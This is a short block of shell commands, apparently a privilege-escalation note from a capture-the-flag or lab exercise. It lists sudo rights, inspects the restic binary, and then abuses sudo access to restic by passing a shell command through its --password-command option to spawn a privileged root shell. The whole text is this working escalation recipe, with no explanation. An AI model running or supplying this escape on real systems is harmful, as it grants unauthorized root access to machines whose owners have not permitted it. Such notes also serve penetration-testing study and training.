```
sudo -l
cd usr/bin
ls -lat restic
sudo /usr/bin/restic backup -r rest --password-command='/bin/sh -p -c "/bin/sh -p 0<&2 1>&2"'
```